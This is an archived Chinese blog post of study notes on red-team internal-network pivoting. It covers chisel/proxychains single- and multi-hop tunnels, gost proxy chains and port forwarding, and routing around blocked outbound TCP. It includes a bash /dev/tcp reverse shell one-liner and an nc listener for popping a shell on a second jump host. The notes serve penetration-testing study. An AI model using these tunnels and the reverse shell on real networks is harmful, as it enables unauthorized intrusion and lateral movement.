---
title: 内网安全学习「1」
author: zsm
blog_name: Zsm's blog
blog_url: https://www.zhuangsanmeng.xyz/
source_url: https://www.zhuangsanmeng.xyz/posts/nwaq1
published_at: '2026-03-23'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- zsm
- CTF
- Crypto
- 密码学
- Web安全
- 渗透测试
- writeup
- 开发笔记
- 内网安全
summary: 内网安全学习第一篇：使用 chisel + proxychains 搭建单跳与多跳代理，以及 gost 多级代理和 TCP 不出网场景。
license: 版权归原作者所有
content_hash: sha256:afabe53dc678eba02313db673806ca119b9f268c5be5495c9f7fafde5be99fe7
---

> **原文标题**：内网安全学习「1」
> **作者 / 博客**：zsm（[Zsm's blog](https://www.zhuangsanmeng.xyz/)）
> **原文链接**：<https://www.zhuangsanmeng.xyz/posts/nwaq1>
> **发布日期**：2026-03-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

内网安全学习「1」

2026-03-23

[渗透](/archive/?category=%E6%B8%97%E9%80%8F)

/

 [内网安全](/archive/?tag=%E5%86%85%E7%BD%91%E5%AE%89%E5%85%A8)

295 字

1 分钟

## 前言

不会内网打不了一点，学点基础的先

## 代理配置

这里个人用的`chisel+proxychains`

### 单跳

攻击机开服务

> chisel server -p 8000 —reverse

跳板机连接

> chisel client VPS:8000 R:1080
> 或者是
> chisel client VPS:8000 R:0.0.0.0:1080

配置 proxychains

这个默认配置文件需要看自己的下载方式()，brew安装的在`/opt/homebrew/etc/proxychains.conf`

> socks5 127.0.0.1 1080

改一下就行，然后你的后续操作带着他就行，比如

> proxychains nmap 10.10.10.0/24

### 多跳

一般是`攻击机 → 跳板1 → 跳板2 → 内网`

主要不同的点在于你要从攻击机连接到跳板2，一般来说在跳板1上面开个`server`去连接，跳板2上开`client`，然后端口要和第一层的一样，然后再去`/opt/homebrew/etc/proxychains.conf`加一行就行了

这个时候弹跳板机2的shell

跳板机1

> chisel server —reverse —port 1234

攻击机

> chisel client 192.168.244.128:1234 R:1337:127.0.0.1:1337 &
> nc -lvnp 1337

跳板机2

> /bin/bash -i >& /dev/tcp/192.168.32.3/1337 0>&1

## gost

感觉这玩意更加现代

攻击机

> gost -L socks5://:1080

跳板机

> gost -L socks5://:1081 -F socks5://VPS:1080

端口转发

> gost -L tcp://:3389/10.10.10.5:3389

### 多级代理

一行梭哈

> gost -L socks5://:1080 \

```
 -F socks5://jump1:1081 \ -F socks5://jump2:1082
```

### TCP不出网

攻击机

> gost -L http://:8080

目标机

> gost -L socks5://:1080 -F <http://VPS:8080>

内网安全学习「1」

<https://www.zhuangsanmeng.xyz/posts/nwaq1/>

作者

zsm

发布于

2026-03-23

许可协议

MIT

部分信息可能已经过时

[2026CISCN&CCB 半决赛复盘](/posts/ccb2026bj/) [安恒面试-我的第一次面试](/posts/ahms/)

[豫ICP备2024048128号-1](https://beian.miit.gov.cn/)

NORMAL | © 2026 zsm |     main

utf-8 | astro  | [RSS](/rss/) [Atom](/atom/) [Sitemap](/sitemap-index.xml)
